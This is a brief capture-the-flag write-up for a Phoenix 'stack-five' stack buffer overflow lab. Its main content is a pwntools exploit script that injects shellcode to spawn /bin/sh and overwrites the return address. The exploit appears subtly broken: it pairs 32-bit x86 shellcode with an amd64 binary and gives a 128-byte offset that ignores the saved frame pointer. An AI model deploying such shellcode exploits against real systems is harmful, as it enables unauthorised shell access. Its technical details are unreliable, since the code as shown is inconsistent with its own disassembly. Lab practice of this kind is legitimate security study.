# stack-five

Can you execve("/bin/sh", ...) ?

- first we know that the buffer will be overflowed above 128 bytes
after using pwntools cyclic payload we found that the start of the instruction pointer sits at 128 bytes in offset to the start of the buffer

after debugging we found that the start of the buffer is at `rbp-0x80` so we will use that to redirect the pointer to it's start and overflow the buffer with the intended shellcode

GDB:
```asm
0x400591 <start_level+4>  add    rsp, 0xffffffffffffff80
     0x400595 <start_level+8>  lea    rax, [rbp-0x80]
     0x400599 <start_level+12> mov    rdi, rax
     0x40059c <start_level+15> call   0x4003f0 <gets@plt>
     0x4005a1 <start_level+20> nop
     0x4005a2 <start_level+21> leave
```

stack-five-pwn.py:
```python
from pwn import *

context.binary = elf = ELF('/opt/phoenix/amd64/stack-five')

OFFSET = 128
BUFFER_ADDR = 0x7fffffffe0e0

p = process(elf.path, aslr=False)
gdb.attach(p)
pause()
shellcode = b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x89\xe2\x53\x89\xe1\xb0\x0b\xcd\x80"
payload = shellcode + b'A' * (OFFSET - len(shellcode)) + p64(BUFFER_ADDR)
p.sendline(payload)
p.interactive()
```

## takeaway

- performing a buffer overflow leads to segmentation fault
- i need to perform a buffer overflow, in the overflowed buffer i need to inject machine code to launch a shell, and then redirect the RIP to it.
